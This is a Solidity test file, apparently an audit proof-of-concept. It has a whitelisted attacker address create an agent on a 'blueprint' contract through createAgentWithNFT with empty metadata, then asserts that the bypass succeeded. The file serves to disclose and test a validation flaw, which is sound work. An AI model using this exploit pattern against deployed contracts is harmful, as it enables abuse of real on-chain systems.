// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 0);

        bytes32 pid = keccak256("L07-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, "", attacker, "", 0
        );

        vm.startPrank(attacker);
        bool ok = _bypass("whitelistedUserCreatesAgentViaNFTWithEmptyMetadata", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        (,, bytes32[] memory reqs) = blueprint.getProjectInfo(pid);
        assertEq(reqs.length, 1, "agent not created");
    }
}
